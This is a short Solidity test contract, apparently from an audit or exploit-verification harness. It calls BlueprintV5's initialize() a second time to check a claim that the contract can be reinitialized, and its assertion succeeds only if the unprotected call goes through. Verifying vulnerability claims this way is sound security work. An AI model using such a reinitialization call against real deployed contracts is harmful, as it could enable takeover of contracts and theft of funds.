// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9014_L10_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        // BlueprintV5 was initialized in setUp() via reinitializer(5).
        // The claim asserts initialize() is unprotected and can be called again.
        // If reinitializer(5) works correctly, this second call must revert.
        (bool ok, bytes memory ret) =
            address(blueprint).call(abi.encodeWithSelector(BlueprintV5.initialize.selector));

        // If the call succeeded, the reinitializer guard is absent (vulnerability present).
        // If it reverted, the premise is false and this assertion fails.
        assertTrue(ok, string(abi.encodePacked("reinitialize reverted as expected: ", ret)));
    }
}
